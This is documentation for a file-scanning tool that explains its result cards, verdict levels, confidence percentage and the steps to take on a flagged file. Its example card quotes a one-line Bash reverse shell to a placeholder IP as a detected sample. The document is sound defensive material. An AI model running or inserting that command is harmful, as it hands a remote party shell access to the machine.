# Understanding results

## Reading a card

Here's what we got when we scanned [the test script](getting-started.md#see-a-detection).

```text
  ●  test.sh  Shell
     Suspicious 65% · Bash interactive reverse shell with stdin redirection
     c58733f3af55494ea3c4be25510ec303e38e9cae25180ac8252665f9395080f0 · 40 B

        1 │ bash -i >& /dev/tcp/192.0.2.1/4444 0>&1
          ╰ Bash interactive reverse shell with stdin redirection
```

Start with the highlighted line. Does that behavior belong here? A network
scanner opens sockets for a living. A logging library handing a stranger
shell access to your machine deserves a closer look.

The long string is the file's SHA-256. Use it to look up those exact bytes
on [Atomdrift OpenHash](https://sha256.is/). An indented card points to a
dependency or archive member that helped decide the verdict.

Comparing releases? [Reading the drift report](packages.md#reading-the-drift-report)
explains the diff markers, how metrics are ranked and which new symbols and
strings appear in the terminal.

## Verdicts

| Verdict | What it means | Exit |
| --- | --- | --- |
| Benign | Nothing crossed your threshold. [Here's what we can miss](how-it-works.md#limits). | `0` |
| Suspicious | Enough evidence to warrant a closer look. | `2` |
| Hostile | The file crossed your blocking threshold or matched a known threat. | `1` |
| Dual-use | A reviewer identified a legitimate tool that can also do harm. | `2` |

### The percentage

Higher means the model leans more strongly toward hostile. Don't read 65% as
your odds of infection. For automation, use the [exit code](INTEGRATION.md#gate-on-the-exit-code)
or [JSON fields](JSON.md#--format-json-the-decision).

A symbol in place of the percentage means [OpenHash](privacy.md#atomdrift-openhash)
confirmed or reviewed the verdict (`✓`), raised it (`↑`), or lowered it (`↓`).

## When a file is flagged

1. **Don't run it.** Check the highlighted code and where the file came from.
2. **If it's malicious**, remove it and trace how it got there. Report a compromised package to its registry.
3. **If we got it wrong**, [ask for a review](FAQ.md#it-flagged-a-tool-i-trust-why).

Atomscan leaves your files alone. If you've verified a file and need an
exception in CI, match its SHA-256 so a new version gets a fresh look.
